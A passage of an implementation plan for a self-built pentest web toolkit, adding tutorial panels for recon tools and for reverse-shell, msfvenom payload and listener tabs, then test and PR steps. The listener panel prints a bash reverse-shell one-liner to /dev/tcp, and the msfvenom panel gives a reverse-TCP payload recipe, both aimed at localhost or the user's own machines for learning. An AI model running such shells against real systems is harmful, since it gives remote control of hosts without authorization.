In `src/pentk_web/static/index.html`, find the nmap section's existing details block:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer">What does nmap do?</summary>
        <p class="mt-2">nmap finds which TCP ports are open on a target and tries to identify the service running on each. It is the first thing you run on a new box. Results tell you what to attack next.</p>
      </details>
```

Replace with:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What does nmap do?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Sends a TCP connect attempt to each <a class="text-blue-600 underline" href="#glossary-term-port" onclick="showTab('glossary')">port</a> on the target and reports which ones accepted the connection, plus what <a class="text-blue-600 underline" href="#glossary-term-service" onclick="showTab('glossary')">service</a> is running there.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>First thing you run on every new box. Tells you the attack surface — without it you have nothing to enumerate. Comes after subfinder (when you have a domain and want to know which subdomains exist) and before whatweb / ffuf / gobuster (which need an open HTTP port to chew on).</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>The <strong>Port</strong> column shows port number + protocol (e.g. <code>22/tcp</code>).</li>
          <li>The <strong>State</strong> column says <code>open</code> when something is actively accepting connections. Closed/filtered ports aren't shown.</li>
          <li>The <strong>Service</strong> column is nmap's guess at what's listening — version included when it could fingerprint it. <code>OpenSSH 9.1</code> and <code>nginx 1.18.0</code> are good leads to research for known CVEs.</li>
          <li>If it says "No open ports found," the host either has no exposed services or a firewall is dropping packets. Try <code>-Pn</code> equivalents (already on) or check with ping first.</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local:</span> Target <code>127.0.0.1</code>, ports <code>8000</code>. The toolkit itself is listening on 8000 — you should see one open port (your own uvicorn).</p>
          <p><span class="font-medium">Public:</span> Target <code>scanme.nmap.org</code>, ports left blank. nmap explicitly authorizes this host for testing. Expect 22/ssh and 80/http.</p>
        </div>
      </details>
```

- [ ] **Step 2: Replace ffuf panel**

Find the ffuf existing details:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer">What does ffuf do?</summary>
        <p class="mt-2">ffuf finds hidden web pages by trying words from a list against a <code>FUZZ</code> placeholder in the URL...</p>
      </details>
```

Replace with:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What does ffuf do?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Brute-forces hidden web paths by substituting each entry from a wordlist into the <code>FUZZ</code> placeholder in your URL, sending each request, and reporting which ones the server actually answered (i.e. didn't return 404).</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>Right after nmap finds an open HTTP port. Good for finding admin panels, backup files, exposed config, hidden APIs. Pairs with whatweb — whatweb tells you what tech is running, ffuf finds the unlisted endpoints. Slower than gobuster's dir mode but more flexible.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>The <strong>URL/Path</strong> column shows what ffuf hit that returned a non-default response.</li>
          <li>The <strong>Status</strong> column is the HTTP code: <code>200</code> means the page exists, <code>301/302</code> means a redirect (often to a login), <code>403</code> means it exists but you can't see it (still useful — a hidden admin panel often returns 403).</li>
          <li>The <strong>Length</strong> column is the response body size. Suspicious if many entries have the exact same length — that often means the server is returning a generic page for everything (false positives).</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local:</span> In a WSL terminal, run <code>python3 -m http.server 9090</code>. Then in this form: target URL <code>http://127.0.0.1:9090/FUZZ</code>, wordlist <code>/snap/seclists/current/Discovery/Web-Content/common.txt</code>. You'll see a few hits for things like <code>.git</code>, <code>.bashrc</code> if your WSL home dir has them.</p>
          <p><span class="font-medium">Public:</span> Target <code>http://example.com/FUZZ</code> with the same wordlist. Most paths return 404; you'll see a 200 for <code>/</code> or similar.</p>
        </div>
      </details>
```

- [ ] **Step 3: Replace gobuster panel**

Find the gobuster existing details and replace with:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What does gobuster do?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Brute-forces three different things depending on mode: <strong>dir</strong> finds hidden web paths (like ffuf), <strong>dns</strong> finds subdomains by trying names against the apex, <strong>vhost</strong> finds virtual hosts running on the same IP by varying the HTTP <code>Host</code> header.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>Pick mode based on what you have: a URL → <code>dir</code> or <code>vhost</code>; a domain you want subdomains for → <code>dns</code>. Use after subfinder (which is passive OSINT) when you want active brute-force on top. <code>dir</code> mode overlaps with ffuf — pick whichever you prefer; the output is similar.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>In <strong>dir</strong> mode: lines like <code>/admin (Status: 301)</code> — same interpretation as ffuf statuses.</li>
          <li>In <strong>dns</strong> mode: lines like <code>Found: api.example.com</code> — every line is a real subdomain.</li>
          <li>In <strong>vhost</strong> mode: lines like <code>Found: dev.example.com (Status: 200) [Size: 4321]</code> — virtual hosts the server answers to differently than the apex.</li>
          <li>If the run finishes silently with no findings, the wordlist may be too small or the target is rate-limiting you (status 429, often hidden in stderr).</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local (dir mode):</span> Spin up <code>python3 -m http.server 9090</code> in a WSL terminal. In this form: mode <code>dir</code>, target <code>http://127.0.0.1:9090/</code>, wordlist <code>/snap/seclists/current/Discovery/Web-Content/common.txt</code>.</p>
          <p><span class="font-medium">Public (dns mode):</span> Mode <code>dns</code>, target <code>example.com</code>, wordlist <code>/snap/seclists/current/Discovery/DNS/subdomains-top1million-110000.txt</code>.</p>
        </div>
      </details>
```

- [ ] **Step 4: Verify**

```bash
grep -c '<h4 class="font-semibold mt-3 mb-1">What it does</h4>' src/pentk_web/static/index.html
```

Expected: 5 (2 from Task 4 + 3 from this task).

- [ ] **Step 5: Commit**

```bash
git add src/pentk_web/static/index.html
git commit -m "feat(web): teaching panels for nmap, ffuf, gobuster

4-section structure with literal Try-this-first examples (local
python3 http.server + public scanme.nmap.org / example.com).
Cross-links to glossary terms port, service on first occurrence."
```

---

## Task 6: whatweb + subfinder teaching panels

**Files:** `src/pentk_web/static/index.html`

- [ ] **Step 1: Replace whatweb panel**

Find existing whatweb details and replace with:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What does whatweb do?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Fingerprints a single web page — what HTTP server is running (nginx vs Apache vs IIS), what CMS (WordPress, Drupal, etc.), what JS frameworks, what plugins, often with version numbers.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>Right after nmap finds an open HTTP port. Tells you what tech the target is running, which tells you what known vulnerabilities to look up. Pairs with ffuf — whatweb is "what's running here," ffuf is "what hidden URLs exist here." Aggression 1 is passive (good for stealth and Tor); 3 and 4 send extra requests.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>Each line lists one component whatweb identified, e.g. <code>nginx[1.18.0]</code> or <code>WordPress[6.2.1]</code>.</li>
          <li>Bracketed values are versions when known. Without a version, search the component name + "vulnerabilities."</li>
          <li>Empty output usually means whatweb couldn't fetch the page at all — check the URL and proxy settings.</li>
          <li>Common interesting fingerprints: <code>HTTPServer</code>, <code>Title</code>, <code>X-Powered-By</code>, <code>Cookies</code> (named cookies often reveal the framework).</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local:</span> Target URL <code>http://127.0.0.1:8000</code> (the toolkit itself). Should fingerprint as <code>uvicorn</code> or similar Python/ASGI server.</p>
          <p><span class="font-medium">Public:</span> Target URL <code>https://example.com</code>. Returns minimal but real fingerprint info from a known stable target.</p>
        </div>
      </details>
```

- [ ] **Step 2: Replace subfinder panel**

Find existing subfinder details and replace with:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What does subfinder do?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Finds subdomains of a target by querying public OSINT sources — certificate transparency logs, AlienVault, HackerTarget, Wayback Machine, etc. Passive: it never touches the target itself, only third-party records.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>First thing in <a class="text-blue-600 underline" href="#glossary-term-recon" onclick="showTab('glossary')">recon</a> when your target is a domain (not just an IP). Reveals scope you didn't know about — staging servers, dev portals, forgotten APIs. Pairs with gobuster's dns mode (which is active brute-force) for more coverage. Always runs with <code>direct</code> egress — <a class="text-blue-600 underline" href="#glossary-term-tor" onclick="showTab('glossary')">Tor</a> would proxy the OSINT API queries, not the queries-about-the-target, so it gains nothing.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>One line per discovered subdomain. Some will be alive, some long-dead — subfinder doesn't probe.</li>
          <li>Big targets return hundreds of subdomains in seconds. Pipe the list into nmap or httpx to see which still resolve.</li>
          <li>If it returns nothing, either the domain has no public subdomain footprint (unusual for real targets), or the OSINT sources are rate-limiting you — try again later.</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Public:</span> Domain <code>hackerone.com</code>. Returns dozens of subdomains in 5-10 seconds — a known target with lots of public infrastructure.</p>
          <p>(No local option — passive OSINT needs a real domain to query.)</p>
        </div>
      </details>
```

- [ ] **Step 3: Verify**

```bash
grep -c '<h4 class="font-semibold mt-3 mb-1">What it does</h4>' src/pentk_web/static/index.html
```

Expected: 7 (5 from previous + 2 from this task).

- [ ] **Step 4: Commit**

```bash
git add src/pentk_web/static/index.html
git commit -m "feat(web): teaching panels for whatweb and subfinder

4-section structure. subfinder panel notes the always-direct
egress and links to glossary terms recon and Tor."
```

---

## Task 7: revshell, msfvenom, listener teaching panels

**Files:** `src/pentk_web/static/index.html`

- [ ] **Step 1: Replace revshell panel**

Find existing revshell details and replace with:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What is a reverse shell?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Renders a one-liner in your chosen language that, when pasted into a compromised target, makes the target connect back to your <a class="text-blue-600 underline" href="#glossary-term-lhost" onclick="showTab('glossary')">LHOST</a>:<a class="text-blue-600 underline" href="#glossary-term-lport" onclick="showTab('glossary')">LPORT</a> instead of you connecting to it.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>Once you have a way to execute code on the target (a vulnerable web shell upload, RCE in some service, etc.) and want a real shell. Always start the <a class="text-blue-600 underline" href="#glossary-term-listener" onclick="showTab('glossary')">listener</a> tab first — if the payload runs before the listener is up, the connection bounces. Picks language by what's on the target: <code>bash</code> for most Linux, <code>powershell</code> for Windows, <code>php</code> when you have file upload to a PHP web app.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>One literal one-liner with your LHOST and LPORT baked in. Copy-paste it onto the target.</li>
          <li>Different languages have different escaping rules — if a one-liner doesn't work, try a different language for the same target.</li>
          <li><code>ncat-mkfifo</code> is a fallback for when the target's <code>nc</code> doesn't have <code>-e</code>. <code>nc -e</code> is the simplest but only works with legacy netcat-traditional.</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local:</span> LHOST <code>127.0.0.1</code>, LPORT <code>4444</code>, language <code>bash</code>. Start the Listener tab on port 4444 first, then in another WSL terminal run the generated one-liner. You should see "[listener] connected" + a real shell prompt.</p>
          <p><span class="font-medium">Public:</span> LHOST = your Tailscale IP (auto-filled), LPORT <code>4444</code>. Same flow but the target on a different machine in your tailnet can reach you.</p>
        </div>
      </details>
```

- [ ] **Step 2: Replace msfvenom panel**

Find existing msfvenom details and replace with:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What does msfvenom do?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Builds a binary <a class="text-blue-600 underline" href="#glossary-term-payload" onclick="showTab('glossary')">payload</a> file (Linux ELF, Windows EXE, PHP/JSP web shell, raw shellcode, Python script) that, when run on the target, opens a reverse shell back to your LHOST:LPORT.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>When you need a binary instead of a one-liner — e.g. file-upload vulnerabilities where you can drop an EXE on a Windows box, or an LFI where you can include a PHP file. Same listener flow as revshell: start the listener first, drop the file, run it on target. The output file lands at <code>~/.pentk/payloads/&lt;engagement-id&gt;/&lt;filename&gt;</code> and you can download it via the green button after the scan finishes.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>Green info card showing payload type, format, LHOST:LPORT, file size, and a download link.</li>
          <li>The download button hits the toolkit's API and streams the binary to your browser — works on phone too.</li>
          <li>If the card says "0 KB" or the download 404s, msfvenom errored — open the "Raw msfvenom stdout (advanced)" details to see why.</li>
          <li>Common error: format doesn't match payload (e.g. <code>linux/x64/...</code> with <code>format=exe</code>) — pick matching pairs.</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local:</span> Payload <code>linux/x64/shell_reverse_tcp</code>, format <code>elf</code>, LHOST <code>127.0.0.1</code>, LPORT <code>4444</code>, filename <code>test.elf</code>. Start a listener on 4444, download the file, run <code>chmod +x test.elf && ./test.elf</code> in WSL. You should catch a shell.</p>
          <p><span class="font-medium">Public:</span> Same but LHOST = your Tailscale IP. Drop the file on another tailnet box and run it there.</p>
        </div>
      </details>
```

- [ ] **Step 3: Replace listener panel**

Find existing listener details and replace with:

```html
      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What does the listener do?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Binds a TCP port on this machine and waits for a <a class="text-blue-600 underline" href="#glossary-term-reverse-shell" onclick="showTab('glossary')">reverse shell</a> to call in. Once a connection arrives, you get an interactive terminal in this page (yes, even on your phone) — sudo prompts, vi, htop all work because we allocate a real PTY.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>Always BEFORE you run a payload on the target. The listener has to be up and waiting; if the payload runs first, the target's connect attempt fails and you have to re-trigger. The LPORT here MUST match the LPORT in your revshell or msfvenom output — that's the most common mistake.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>Status line shows <code>Listener #N on port LPORT (waiting for callback)</code> — that's the catcher up and waiting.</li>
          <li>When a payload calls in, you see a black terminal pane fill with whatever shell prompt the target gave (often a <code>$</code> for Linux or <code>C:\&gt;</code> for Windows).</li>
          <li>Type into the box like any terminal. Output streams back over WebSocket — Ctrl+C kills the foreground process on the target, not the listener.</li>
          <li>If you tab away and come back, the connection is gone — the toolkit disposes the WebSocket on tab change. Start fresh on the target side.</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local:</span> LPORT <code>4444</code>. Hit Start. Then in another WSL terminal: <code>bash -i &gt;&amp; /dev/tcp/127.0.0.1/4444 0&gt;&amp;1</code>. The black pane should fill with a bash prompt and respond to <code>whoami</code>, <code>ls</code>, etc.</p>
          <p>(No public-target option — listener is by definition a local catcher.)</p>
        </div>
      </details>
```

- [ ] **Step 4: Verify**

```bash
grep -c '<h4 class="font-semibold mt-3 mb-1">What it does</h4>' src/pentk_web/static/index.html
```

Expected: 10 (full coverage — 2 dashboard/engagements + 3 nmap/ffuf/gobuster + 2 whatweb/subfinder + 3 revshell/msfvenom/listener).

- [ ] **Step 5: Commit**

```bash
git add src/pentk_web/static/index.html
git commit -m "feat(web): teaching panels for revshell, msfvenom, listener

4-section structure for the payload + listener trio. Cross-links
to LHOST, LPORT, listener, payload, reverse shell on first
mention. Try-this-first examples chain together — running all
three locally exercises the full payload-and-catch flow."
```

---

## Task 8: Final review, manual test, push, PR

**Files:** none (verification + git only)

- [ ] **Step 1: Run the panel coverage self-review**

```bash
cd /home/kreature/projects/pentk
echo '=== panel count ==='
grep -c '<h4 class="font-semibold mt-3 mb-1">What it does</h4>' src/pentk_web/static/index.html
echo '=== Try this first count ==='
grep -c '<h4 class="font-semibold mt-3 mb-1">Try this first</h4>' src/pentk_web/static/index.html
echo '=== helper text count ==='
grep -c 'class="text-xs text-slate-500 block mt-0.5"' src/pentk_web/static/index.html
echo '=== glossary anchors ==='
grep -c 'id="glossary-term-' src/pentk_web/static/index.html
echo '=== privado strings remaining (should be CODE values only, not display) ==='
grep -in privado src/pentk_web/static/index.html src/pentk_web/static/app.js src/pentk_runner/egress_check.py | grep -iv 'value="privado"\|privado_ip\|privado_ok\|"privado"' | head -10
```

Expected:
- panel count: **10** (every tab has the 4-section panel)
- "Try this first" count: **10** (every panel has it)
- helper text count: **18+**
- glossary anchors: **16**
- privado-display-string remnants: **none** (only API field values like `value="privado"` or `data.privado_ip` in JS should remain)

Fix any gaps before continuing.

- [ ] **Step 2: Run full test suite**

```bash
source .venv/bin/activate
pytest -q 2>&1 | tail -5
```

Expected: 396 passed, 1 skipped, 2 deselected. (Same count as Plan 3 polish — Plan 4 added no new tests, only updated 4 string assertions in egress tests.)

- [ ] **Step 3: Manual test on phone — coverage walkthrough**

Run `start-pentk.bat` from Desktop. On phone, walk through each tab and verify:

- [ ] Dashboard tab: Run check works, banner says "Proxy OK" (not "Privado OK"), Direct/Proxy IP rows render
- [ ] Dashboard panel: opens, shows 4 sections, "Try this first" mentions Tor 127.0.0.1:9050
- [ ] Engagements tab: panel opens, shows 4 sections, "Try this first" creates `lab-1` successfully
- [ ] nmap: panel renders, "Try this first" recipe (`127.0.0.1` ports `8000`) actually finds the toolkit's own port
- [ ] ffuf: panel renders, helper text under all 3 inputs visible, Origin dropdown shows "Tor / SOCKS5" not "Privado"
- [ ] gobuster, whatweb, subfinder, revshell, msfvenom, listener: panels render with 4 sections each, helpers under inputs, dropdowns relabeled
- [ ] Glossary: tab is reachable (may need horizontal scroll), shows 3 cards (Workflow / Tools / Concepts), glossary links from panels jump correctly

- [ ] **Step 4: Push the branch**

```bash
git push -u origin feat/plan-4-teaching-panels
```

- [ ] **Step 5: Create the PR**

Write the body to a file then call gh:

```bash
cat > /tmp/plan4-pr-body.md <<'EOF'
## Summary

Plan 4 — make pentk teach you while you use it. Three changes:

### 1. Per-tab teaching panels (10 panels)
Every tab gains a `<details>` panel with the same 4-section structure:
- **What it does** (plain, definitional, ~30 words)
- **When to use it** (mentor-y, references workflow neighbors, ~50 words)
- **Reading the output** (conversational, references GUI columns, ~80 words)
- **Try this first** (imperative recipe, Local + Public options, ~5 lines)

Coverage: Dashboard, Engagements, nmap, ffuf, gobuster, whatweb, subfinder, revshell, msfvenom, listener.

### 2. Glossary tab (new 11th tab)
- 8-step recon-to-callback workflow with tab-jump links
- Tools index table with 1-line summary + jump-to-tab buttons
- 16 alphabetical concept entries with `id="glossary-term-X"` anchors
- Per-tab panels cross-link to glossary on first occurrence of each term

### 3. Field-level helper text (18 inputs)
Every form input gains a small grey hint underneath. ≤25 words each, mobile-friendly (no hover dependency, always visible).

### 4. Privado→Proxy display string sweep
- Banners in `egress_check.py`: "Privado tunnel unreachable" → "Proxy unreachable", "Privado OK" → "Proxy OK", "direct and Privado IPs" → "direct and proxy IPs"
- Form `<option>` labels: "Privado SOCKS5 (your IP hidden)" → "Tor / SOCKS5 (your IP hidden)"
- Egress-result row label: "Privado IP" → "Proxy IP"
- API field name and DB column **stay** `privado` (rename out of scope; would need a migration)

### Out of scope (deferred)
Vendor Tailwind locally, plan-3 final-review suggestions, screenshots, i18n, dark mode for panels.

## Test plan
- [x] pytest suite green: 396 passed, 1 skipped, 2 deselected
- [ ] Phone walkthrough: every tab opens its panel and shows 4 sections
- [ ] Glossary tab reachable (horizontal scroll past Listener), all cross-links jump correctly
- [ ] Dashboard banners say "Proxy" not "Privado"

## Merge order
`feat/plan-4-teaching-panels` → `feat/plan-3-polish` → `feat/plan-3-foundation` → `feat/plan-2-foundation` → `main`.
EOF

gh pr create --base feat/plan-3-polish --head feat/plan-4-teaching-panels --title 'Plan 4: teaching panels, glossary, field-level help' --body-file /tmp/plan4-pr-body.md
```

Print the PR URL.

- [ ] **Step 6: Done — comment on the polish PR linking to this one**

```bash
gh pr comment 4 --body "Plan 4 stacked on top — see #5 (or whatever number gh assigns)."
```

(Replace `#5` with the actual PR number from Step 5.)

---

## Self-Review Notes

**Spec coverage:** Every section of the spec maps to a task —
- Per-panel anatomy (4 sections, voice, length budget) → Tasks 4-7
- 10-panel coverage → Tasks 4-7 (2+3+2+3 = 10)
- "Try this first" target catalog → embedded in each panel task
- Glossary tab → Task 3
- Field-level helper text catalog → Task 2
- Privado→Proxy naming cleanup → Task 1
- Test impact (~4 string updates) → Task 1
- Self-review pass → Task 8

**Placeholder scan:** No "TBD"/"TODO". Every panel task contains complete prose. Every helper text is written out. The 16 glossary terms are all defined inline.

**Type/string consistency:** Glossary anchor ids (`glossary-term-X`) match between Task 3's `id=` definitions and Tasks 4-7's `href=` links. The 4 banner strings match between Task 1 Step 2 (test) and Step 4 (impl). Tab data attribute names (`data-tab="glossary"` / `data-pane="glossary"`) match between the new tab button and the new section.

**Risk callouts** (already in the spec, reproduced here for the implementer):
- The glossary's tools-index table duplicates the "What it does" first sentence from each panel. If they fall out of sync, fix both. A code comment near the glossary table in index.html flags this.
- 18+ always-visible helpers may feel cluttered in browser testing. If so, scale back the longest 2-3 first.
- Total content additions are ~500-700 lines into a single index.html. The file will grow from ~335 lines to ~1000+. Acceptable for a single-file frontend; not a refactor target.
